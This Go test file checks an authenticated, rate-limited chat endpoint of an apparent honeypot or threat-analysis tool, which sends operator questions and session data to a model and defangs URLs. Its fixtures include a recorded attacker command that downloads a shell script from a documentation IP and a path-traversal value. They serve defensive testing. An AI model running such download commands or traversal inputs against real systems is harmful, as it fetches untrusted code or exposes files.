package analyst

import (
	"encoding/json"
	"errors"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	"github.com/harperaa/gideon/v3/internal/tracer"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

const (
	chatToken   = "synthetic-token"
	answerReply = `{"answer":"It fetched http://a.example/x"}`
)

func testChat(t *testing.T, config Config, perMinute int) (*chatServer, *fakeModel) {
	t.Helper()
	a, fake, _ := testAnalyst(t, config, answerReply)
	chat, err := newChat(ChatConfig{BearerToken: chatToken, RequestsPerMinute: perMinute}, a)
	require.NoError(t, err)
	return chat, fake
}

func ask(chat *chatServer, body string, change func(*http.Request)) *httptest.ResponseRecorder {
	r := httptest.NewRequest(http.MethodPost, AskPath, strings.NewReader(body))
	r.Header.Set("Authorization", "Bearer "+chatToken)
	r.Header.Set("Content-Type", "application/json; charset=utf-8")
	if change != nil {
		change(r)
	}
	w := httptest.NewRecorder()
	chat.handleAsk(w, r)
	return w
}

func TestChat_RequiresTokenAndLimit(t *testing.T) {
	_, err := newChat(ChatConfig{BearerToken: " ", RequestsPerMinute: 1}, nil)
	assert.ErrorContains(t, err, "bearer token")
	_, err = newChat(ChatConfig{BearerToken: chatToken}, nil)
	assert.Error(t, err)

	config := testConfig()
	config.Chat = ChatConfig{ListenAddress: "127.0.0.1:0", RequestsPerMinute: 1}
	_, err = New(config, make(eventSink, 1))
	assert.ErrorContains(t, err, "bearer token")
	config.Chat = ChatConfig{ListenAddress: "not an address", BearerToken: chatToken, RequestsPerMinute: 1}
	_, err = New(config, make(eventSink, 1))
	assert.ErrorContains(t, err, "analyst chat")
}

func TestChat_Answers(t *testing.T) {
	chat, fake := testChat(t, testConfig(), 10)
	w := ask(chat, `{"question":" What is T1105? "}`, nil)
	require.Equal(t, http.StatusOK, w.Code, w.Body.String())
	assert.Equal(t, "application/json", w.Header().Get("Content-Type"))
	assert.Equal(t, "no-store", w.Header().Get("Cache-Control"))
	assert.Empty(t, w.Header().Get("Access-Control-Allow-Origin"))

	var got askResponse
	require.NoError(t, json.Unmarshal(w.Body.Bytes(), &got))
	assert.Equal(t, askResponse{Answer: "It fetched hxxp://a[.]example/x", Provider: ProviderLocal, Model: DefaultLocalModel}, got)
	assert.True(t, strings.HasSuffix(fake.lastUser(), "Question from the operator:\nWhat is T1105?"))
}

func TestChat_UsesSessionAndReport(t *testing.T) {
	config := testConfig()
	config.ReportsDirectory = reportsDir(t)
	writeReport(t, config.ReportsDirectory, testReport())
	chat, fake := testChat(t, config, 10)
	chat.analyst.Observe(command("s1", "wget http://198.51.100.9/x.sh"))
	chat.analyst.results.Set("s1", &tracer.Analysis{Status: tracer.AnalysisOK, Summary: "earlier summary"})

	w := ask(chat, `{"question":"Explain","sessionId":"s1","sha256":"`+testSHA256+`"}`, nil)
	require.Equal(t, http.StatusOK, w.Code, w.Body.String())
	prompt := fake.lastUser()
	assert.Contains(t, prompt, "wget hxxp://198[.]51[.]100[.]9/x.sh")
	assert.Contains(t, prompt, "earlier summary")
	assert.Contains(t, prompt, "Static analysis report")
	assert.Contains(t, w.Body.String(), `"sessionId":"s1"`)
}

func TestChat_Rejects(t *testing.T) {
	withReports := testConfig()
	withReports.ReportsDirectory = reportsDir(t)
	for name, tc := range map[string]struct {
		body   string
		change func(*http.Request)
		status int
	}{
		"no token":         {`{"question":"q"}`, func(r *http.Request) { r.Header.Del("Authorization") }, http.StatusUnauthorized},
		"wrong token":      {`{"question":"q"}`, func(r *http.Request) { r.Header.Set("Authorization", "Bearer x") }, http.StatusUnauthorized},
		"method":           {``, func(r *http.Request) { r.Method = http.MethodGet }, http.StatusMethodNotAllowed},
		"content type":     {`{"question":"q"}`, func(r *http.Request) { r.Header.Set("Content-Type", "text/plain") }, http.StatusUnsupportedMediaType},
		"not JSON":         {`question`, nil, http.StatusBadRequest},
		"unknown field":    {`{"question":"q","system":"x"}`, nil, http.StatusBadRequest},
		"trailing data":    {`{"question":"q"}{}`, nil, http.StatusBadRequest},
		"empty question":   {`{"question":"  "}`, nil, http.StatusBadRequest},
		"long question":    {`{"question":"` + strings.Repeat("q", maxQuestionBytes+1) + `"}`, nil, http.StatusBadRequest},
		"long session ID":  {`{"question":"q","sessionId":"` + strings.Repeat("s", maxSessionIDBytes+1) + `"}`, nil, http.StatusBadRequest},
		"path as SHA-256":  {`{"question":"q","sha256":"../secret"}`, nil, http.StatusBadRequest},
		"large body":       {`{"question":"` + strings.Repeat("q", maxChatBodyBytes) + `"}`, nil, http.StatusRequestEntityTooLarge},
		"unknown session":  {`{"question":"q","sessionId":"none"}`, nil, http.StatusNotFound},
		"unknown artifact": {`{"question":"q","sha256":"` + testSHA256 + `"}`, nil, http.StatusNotFound},
	} {
		t.Run(name, func(t *testing.T) {
			chat, fake := testChat(t, withReports, 10)
			w := ask(chat, tc.body, tc.change)
			assert.Equal(t, tc.status, w.Code, w.Body.String())
			assert.Zero(t, fake.calls(), "the model is not asked")
		})
	}
	t.Run("no report directory", func(t *testing.T) {
		chat, _ := testChat(t, testConfig(), 10)
		assert.Equal(t, http.StatusNotFound, ask(chat, `{"question":"q","sha256":"`+testSHA256+`"}`, nil).Code)
	})
}

func TestChat_RateLimit(t *testing.T) {
	chat, _ := testChat(t, testConfig(), 2)
	for range 5 {
		// Without the token, requests do not use up the limit.
		ask(chat, `{"question":"q"}`, func(r *http.Request) { r.Header.Del("Authorization") })
	}
	assert.Equal(t, http.StatusOK, ask(chat, `{"question":"q"}`, nil).Code)
	assert.Equal(t, http.StatusOK, ask(chat, `{"question":"q"}`, nil).Code)
	w := ask(chat, `{"question":"q"}`, nil)
	assert.Equal(t, http.StatusTooManyRequests, w.Code)
	assert.NotEmpty(t, w.Header().Get("Retry-After"))
}

func TestChat_LimitsConcurrentQuestions(t *testing.T) {
	chat, fake := testChat(t, testConfig(), 10)
	block := make(chan struct{})
	fake.block = block
	done := make(chan int, maxChatsAtOnce)
	for range maxChatsAtOnce {
		go func() { done <- ask(chat, `{"question":"q"}`, nil).Code }()
	}
	require.Eventually(t, func() bool { return fake.calls() == maxChatsAtOnce }, 10*time.Second, time.Millisecond)
	assert.Equal(t, http.StatusServiceUnavailable, ask(chat, `{"question":"q"}`, nil).Code)
	close(block)
	for range maxChatsAtOnce {
		assert.Equal(t, http.StatusOK, <-done)
	}
}

// The prompts that explain something describe an object with many fields, which
// the model fills in. To a question it often answers with plain text.
func TestChat_AcceptsPlainTextWhereAnalysesNeedJSON(t *testing.T) {
	const text = "It downloads a script and runs it."
	chat, fake := testChat(t, testConfig(), 10)
	fake.reply = validReply
	explained := chat.analyst.analyzeSession(testSession("$ id")).Analysis
	require.Equal(t, tracer.AnalysisOK, explained.Status)

	fake.reply = text
	w := ask(chat, `{"question":"What does it do?"}`, nil)
	require.Equal(t, http.StatusOK, w.Code, w.Body.String())
	var got askResponse
	require.NoError(t, json.Unmarshal(w.Body.Bytes(), &got))
	assert.Equal(t, text, got.Answer)
}

func TestChat_FailsClosed(t *testing.T) {
	for name, change := range map[string]func(*fakeModel){
		"model error":   func(m *fakeModel) { m.err = errors.New("secret upstream detail") },
		"invalid reply": func(m *fakeModel) { m.reply = `{"text":"secret upstream detail"}` },
	} {
		t.Run(name, func(t *testing.T) {
			chat, fake := testChat(t, testConfig(), 10)
			change(fake)
			w := ask(chat, `{"question":"q"}`, nil)
			assert.Equal(t, http.StatusBadGateway, w.Code)
			assert.JSONEq(t, `{"error":"analysis unavailable"}`, w.Body.String())
		})
	}
}

func TestChat_Listener(t *testing.T) {
	a, _, _ := testAnalyst(t, testConfig(), answerReply)
	chat, err := startChat(ChatConfig{ListenAddress: "127.0.0.1:0", BearerToken: chatToken, RequestsPerMinute: 10}, a)
	require.NoError(t, err)
	defer chat.close()

	client := &http.Client{Timeout: 10 * time.Second}
	r, err := http.NewRequest(http.MethodPost, "http://"+chat.addr()+AskPath, strings.NewReader(`{"question":"q"}`))
	require.NoError(t, err)
	r.Header.Set("Authorization", "Bearer "+chatToken)
	r.Header.Set("Content-Type", "application/json")
	response, err := client.Do(r)
	require.NoError(t, err)
	response.Body.Close()
	assert.Equal(t, http.StatusOK, response.StatusCode)

	response, err = client.Get("http://" + chat.addr() + "/")
	require.NoError(t, err)
	response.Body.Close()
	assert.Equal(t, http.StatusNotFound, response.StatusCode)
}
